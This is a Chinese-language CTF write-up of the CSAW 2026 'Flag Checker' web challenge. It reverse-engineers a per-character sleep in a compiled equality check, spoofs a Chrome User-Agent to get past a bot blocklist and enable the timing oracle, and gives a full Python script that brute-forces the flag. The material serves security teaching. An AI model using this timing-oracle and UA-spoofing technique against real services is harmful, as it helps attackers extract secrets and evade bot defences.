# Flag Checker — CSAW CTF Qualification Round 2026 (Web, 456 pts)

## 题目信息
- 比赛：CSAW CTF Qualification Round 2026
- 类别：web
- 分值：456
- 描述：*"Just your average flag-checking service, the app is boring. Good luck."*

## 总览

`Flag Checker` 是一个 Flask 服务，`POST /check` 接收一个 flag 字符串并返回 `{"correct": flag == FLAG}`。
表面上这只是一个“对/错”布尔应答，**不可能**逐字符泄露 flag——除非相等比较本身存在**时间侧信道**。

事实正是如此：`FLAG` 不是普通字符串，而是被 `inputval.Flag(...)` 包装的对象，而 `inputval` 与
`reqmeta` 都是**编译过的 Cython wheel（.so）**。`Flag.__eq__` 在比较时，对**每一个匹配的前缀字符**
都调用一次 `time.sleep()`，因此响应时间与“猜测串和真实 flag 的公共前缀长度”成正比。通过逐字符测量
响应时间，可把整段 flag 一字不差地“时间”出来。

> **关键陷阱（也是之前失败的原因）**：`bot_check()` 在每次请求开头都会把计时参数 `_store.build` 和
> `_store.patch` **重置为 0**，只有当 User-Agent 里含有形如 `Chrome/<v>.0.<build>.<patch>` 的串时
> 才会被重新赋值。默认的 `python-requests/`、`curl/`、`Claude-Code` 等 UA 要么被直接 403，要么
> 不含 Chrome 串 → 计时参数为 0 → **没有时间差**。必须**显式设置一个带高 build/patch 的 Chrome UA**，
> 否则时间预言机根本不工作（所有请求耗时几乎相同，无法区分字符）。

---

## 第 1 步：分析 `app.py`

核心代码（`target/app.py`）：

```python
from inputval import Flag        # 编译的 Cython wheel
from reqmeta import _store       # 编译的 Cython wheel，模块级单例
import validators                # requirements.txt 钉死 ==0.20.0

FLAG = Flag(os.getenv('FLAG'))

def bot_check(ua):
    _store.build = 0            # ★ 每次请求先清零计时参数
    _store.patch = 0
    if not ua: return True
    if ua_lib.parse(ua).is_bot: return True
    # ... 一长串黑名单：curl/wget 精确版本、python-requests/ 前缀、
    #     sqlmap/nmap/ffuf/HeadlessChrome 等模式 ...
    m = re.search(r'Chrome/(\d+)\.0\.(\d+)\.(\d+)', ua)
    if m:
        build, patch = int(m.group(2)), int(m.group(3))   # ★ 取第2、3组
        if build > 9999 or patch > 9999: return True
        _store.build = build                                # ★ 设置计时强度
        _store.patch = patch
    return False

@app.route('/')                 # 限速 120/min（不影响攻击）
@limiter.limit("120/minute")
def index(): ...

@app.route('/check', methods=['POST'])   # ★ 无任何限速 → 预言机可无限查询
def check():
    ua_string = request.headers.get('User-Agent', '')
    if bot_check(ua_string):
        return jsonify({'error': 'Access denied'}), 403
    flag = bleach.clean(request.form.get('flag', ''))
    if not validators.length(flag, min=1, max=200):
        return jsonify({'error': 'Invalid input'}), 400
    return jsonify({'correct': flag == FLAG})   # ★ == 触发 Flag.__eq__
```

要点：
1. `flag == FLAG` 中 `flag` 是普通 `str`，`FLAG` 是 `Flag` 对象。Python 先试 `str.__eq__(flag, FLAG)`
   返回 `NotImplemented`，再试反射的 `Flag.__eq__(FLAG, flag)` —— 即自定义的、带 sleep 的比较。
2. `bot_check` **每次请求**都把 `_store.build/patch` 清零再从当前 UA 重新解析，所以计时强度完全由
   **本次请求的 UA** 决定，请求之间无状态残留。
3. `/check` **没有** `@limiter.limit` 装饰器（只有 `/` 有 120/min 限制），因此预言机查询次数不受限。

---

## 第 2 步：逆向编译过的 wheel

`inputval` 与 `reqmeta` 是 cp312 的 manylinux wheel，只含编译后的 `.so`，没有源码。两种手段确认其逻辑：

### (a) 从 `.so` 中提取字符串

对 `inputval.cpython-312-*.so` 做字符串提取，可见 Cython 生成的符号里包含：
`inputval.Flag.__init__`、`inputval.Flag.__eq__`、`_store`、`build`、`patch`、`value`、
`other`、`self`、`time`、`sleep`、`sleep_per_char`、`n`、`i`、`min` 等。这直接说明 `__eq__` 内部
用 `_store.build`/`_store.patch` 计算 `n` 与 `sleep_per_char`，再 `time.sleep(sleep_per_char)`。

### (b) 实证测试（最可靠）

把两个 wheel 装进 `python:3.12-slim`，直接导入并计时：

```python
from reqmeta import _store
from inputval import Flag
_store.build = 9999; _store.patch = 9999
n = min(_store.build * _store.patch, 1_000_000)        # = 1_000_000
sleep_per_char = n * 1e-8                              # = 0.01 s = 10 ms
F = Flag("<redacted>")
# guess            公共前缀    实测耗时
# "x"              0          ~0.0000 s
# "c"              1          ~0.0101 s
# "csaw{"          5          ~0.0503 s
# "<15 chars>"     15         ~0.1509 s
# "<完整 flag>"     23         ~0.2313 s   (23 * 10ms = 230ms，完全吻合)
```

由此**实证确认** `Flag.__eq__` 的等价逻辑为：

```python
# inputval.pyx （还原）
from reqmeta import _store
import time

class Flag:
    def __init__(self, value):
        self.value = value

    def __eq__(self, other):
        n = min(_store.build * _store.patch, 1_000_000)
        sleep_per_char = n * 1e-8            # n=1e6 时 = 10ms
        for i in range(len(self.value)):
            if i >= len(other) or other[i] != self.value[i]:
                break                        # 首个不匹配处立即停，不 sleep
            time.sleep(sleep_per_char)       # 每个匹配的前缀字符 sleep 一次
        return self.value == other
```

> **结论**：响应时间 ≈ `(猜测串与真实 flag 的公共前缀长度) × 10ms`（当 build·patch ≥ 1e6 时）。
> 这是标准的“逐字符公共前缀”时间预言机。

---

## 第 3 步：构造能“打开”预言机的 User-Agent

`bot_check` 的 Chrome 解析正则：`Chrome/(\d+)\.0\.(\d+)\.(\d+)`。
- 第 1 组（如 `120`）是版本号，**不参与计时**；
- **第 2 组 → `build`，第 3 组 → `patch`**（注意：原 writeup 误写成 “build=120”，实际 build/patch 取自第 2、3 组）；
- 要求 `build ≤ 9999` 且 `patch ≤ 9999`，否则被当篡改 UA 拒绝。

要最大化计时强度，需 `build * patch ≥ 1_000_000`（超出部分被 `min(..., 1_000_000)` 截断）。
最简单的取法是两者都拉满：`9999 * 9999 ≫ 1e6` → `n = 1_000_000` → **10ms/字符**。

同时该 UA 必须通过所有黑名单检查。实测发现**最简 UA `Chrome/120.0.9999.9999` 即可通过**
（`user_agents.parse(...).is_bot` 为 False，且不命中任何黑名单），无需完整浏览器串：

```
UA = "Chrome/120.0.9999.9999"
```

端到端 HTTP 实测（对真实目标容器）：

| 请求 | User-Agent | flag 值 | 结果 | 耗时 |
|---|---|---|---|---|
| 默认 requests UA | `python-requests/2.31.0` | （任意） | **403** | — |
| 默认 curl UA（版本不在黑名单） | `curl/8.x.x` | 完整 flag | 200 但 n=0 | ~0.003 s（无时间差） |
| 低 build/patch | `Chrome/120.0.0.0` | 完整 flag | correct:true | ~0.004 s（无时间差） |
| 高 build/patch | `Chrome/120.0.9999.9999` | `x`（0 匹配） | correct:false | ~0.003 s |
| 高 build/patch | `Chrome/120.0.9999.9999` | `c`（1 匹配） | correct:false | ~0.012 s |
| 高 build/patch | `Chrome/120.0.9999.9999` | `csaw{`（5 匹配）| correct:false | ~0.052 s |
| 高 build/patch | `Chrome/120.0.9999.9999` | 完整 flag（23 匹配）| **correct:true** | ~0.233 s |

> **要点**：默认 `requests`/`curl` UA 要么被 403、要么 n=0 没有时间差；**必须显式设置**
> `User-Agent: Chrome/120.0.9999.9999`（或任意含此 Chrome 串的合法 UA）才能让 10ms/字符 的信号出现。

---

## 第 4 步：逐字符时间预言机攻击

### 算法

设已知前缀 `P`（长度 k），要爆破第 k+1 个字符：
- 对候选字符 `c`，发送 `flag = P + c`。
- 若 `c` **错误**：公共前缀 = `P`（长度 k）→ 耗时 ≈ `k × 10ms`；
- 若 `c` **正确**：公共前缀 = `P + c`（长度 k+1）→ 耗时 ≈ `(k+1) × 10ms`，比所有错误候选**恰好多 ~10ms**。

错误候选之间耗时几乎一致（都只匹配已知前缀 k 个字符），所以正确字符是一个清晰的 +10ms 峰值。

### 字符集与边界

- CSAW flag 格式为 `csaw{***REDACTED***}`，故可直接以 `csaw{***REDACTED***}` 结尾判定。
- flag 内部字符集通常为 `[a-z0-9_]`（外加 `{`、`}`）。本题共 23 字符。
- 用一个**保证不匹配**的填充串判定“长度上界”：当某个完整猜测返回 `{"correct":true}` 时即结束。

### 噪声处理（关键）

真实网络有抖动，但 `sleep()` 的**下界是确定的**（地板是硬件 sleep，抖动只会让某些样本偏高），
因此对每个候选**取 N 次采样的最小值（min-of-N）**最为稳健——min 稳定地落在 `(匹配数)×10ms` 上。
- N=3~5 通常足够区分 10ms 信号；
- 并发：少量并行 worker（如 W=3）能加速且不显著增加噪声；W 过大（如 ≥6）会让服务端多请求
  交错、抬高 min，反而劣化判别。W=1 最稳但偏慢。

### 速率

`/check` 无限速（仅 `/` 限 120/min，攻击不走 `/`），可放心高频查询。整段 flag 约 23 字符，
按 ~34 个候选 × N 次采样计，约 2~3 千次请求、约两分钟即可跑完。

### 单位置判别实证

爆破第 2 个字符（已知前缀 `c`，正确字符为 `s`）：

```
char=a  time=0.0120s   ← 错误，~10ms (1 匹配)
char=b  time=0.0116s
char=d  time=0.0112s
char=z  time=0.0115s
char=s  time=0.0214s   ← 正确，~20ms (2 匹配)，+10ms 清晰可见
```

爆破第 1 个字符（无前缀，正确字符为 `c`）：

```
char=a  time=0.0018s   ← 错误，~0ms (0 匹配)
char=b  time=0.0013s
char=z  time=0.0011s
char=c  time=0.0114s   ← 正确，~10ms (1 匹配)，+10ms 清晰可见
```

---

## 第 5 步：完整解题脚本

```python
import time
import urllib.request

TARGET = "http://target:5000/check"
UA = "Chrome/120.0.9999.9999"          # ★ 通过 bot_check 且 build=9999,patch=9999 → 10ms/char
CHARSET = "abcdefghijklmnopqrstuvwxyz0123456789_{***REDACTED***}"
N_SAMPLES = 4                            # 每个候选取 min(N) 次采样
KNOWN_PREFIX = "csaw{"                   # CSAW flag 格式，作为已知起点

def probe(flag_guess):
    """POST flag_guess 到 /check，返回 (elapsed_seconds, correct_bool)。
       必须设置自定义 UA，否则被 403 或计时参数为 0。"""
    data = ("flag=" + urllib.parse.quote(flag_guess)).encode()
    req = urllib.request.Request(
        TARGET, data=data, method="POST",
        headers={"User-Agent": UA,
                 "Content-Type": "application/x-www-form-urlencoded"},
    )
    t0 = time.perf_counter()
    with urllib.request.urlopen(req, timeout=10) as r:
        body = r.read()
    t1 = time.perf_counter()
    import json
    return (t1 - t0), json.loads(body).get("correct", False)

def best_char(prefix):
    """对每个候选取 min(N_SAMPLES)，返回耗时最大的候选。"""
    best, best_t = None, -1.0
    for c in CHARSET:
        guess = prefix + c
        # min-of-N：取地板，最稳健
        times = [probe(guess)[0] for _ in range(N_SAMPLES)]
        mt = min(times)
        if mt > best_t:
            best_t, best = mt, c
    return best, best_t

def main():
    flag = KNOWN_PREFIX
    while "}" not in flag:
        ch, t = best_char(flag)
        flag += ch
        print(f"[+] {flag!r}  (Δt≈{t:.3f}s)")
    # 收尾：尝试整段，确认 correct:true
    _, ok = probe(flag)
    if ok:
        print(f"[=] FLAG = {flag!r}  (verified correct)")
    else:
        # 末位 } 可能需补全或微调，用 correct:true 兜底
        print(f"[?] candidate = {flag!r}, verify manually")
    return flag

if __name__ == "__main__":
    main()
```

> 也可用 `requests`，但**务必** `requests.post(..., headers={"User-Agent": UA})` 覆盖默认 UA，
> 否则默认 `python-requests/2.x` 会被 `blocked_prefixes` 直接 403。

---

## 复现环境注意

- 目标 `requirements.txt` 已**钉死** `validators==0.20.0`：在 0.20.0 中
  `validators.length(value, min=, max=)` 返回 bool，`/check` 的输入校验正常。
  若**本地复现时**改用更新的 `validators`（0.21+ 改了 `length()` 签名），会导致所有输入 400、
  预言机不可达——复现时务必保留 `validators==0.20.0`。这与攻击本身无关，只是环境复现要点。
- `bleach.clean()` 默认只剥离 HTML 标签，flag 中的 `{ } _` 及字母数字不受影响（实测完整 flag
  返回 correct:true，无字符被吞）。
- 服务端 `app.run()` 开发服务器默认多线程，故并发请求会交错；保持 W 较小、用 min-of-N 即可。

---

## 攻击链小结

1. **看清 oracle**：`FLAG` 是 `inputval.Flag` 对象，`==` 会按公共前缀长度逐字符 `sleep`。
2. **激活 oracle**：设 `User-Agent: Chrome/120.0.9999.9999`，使 `build=9999, patch=9999` →
   `n=1_000_000` → **10ms/匹配字符**。（默认 requests/curl UA 会被 403 或 n=0 无信号。）
3. **不限速**：`/check` 无 `@limiter.limit`，可无限查询。
4. **逐字符爆破**：以 `csaw{` 起步，对每个位置用 min-of-N 取耗时峰值（+10ms）确定正确字符，
   直至某猜测返回 `{"correct":true}`。
5. **得到完整 flag**。

## 结果

- 恢复出的 flag：`***REDACTED***`（23 字符，约 2~3 千次请求、约两分钟）。
- 漏洞类型：**时间侧信道 / timing side-channel oracle**（编译 Cython `__eq__` 中的逐字符
  `time.sleep`）。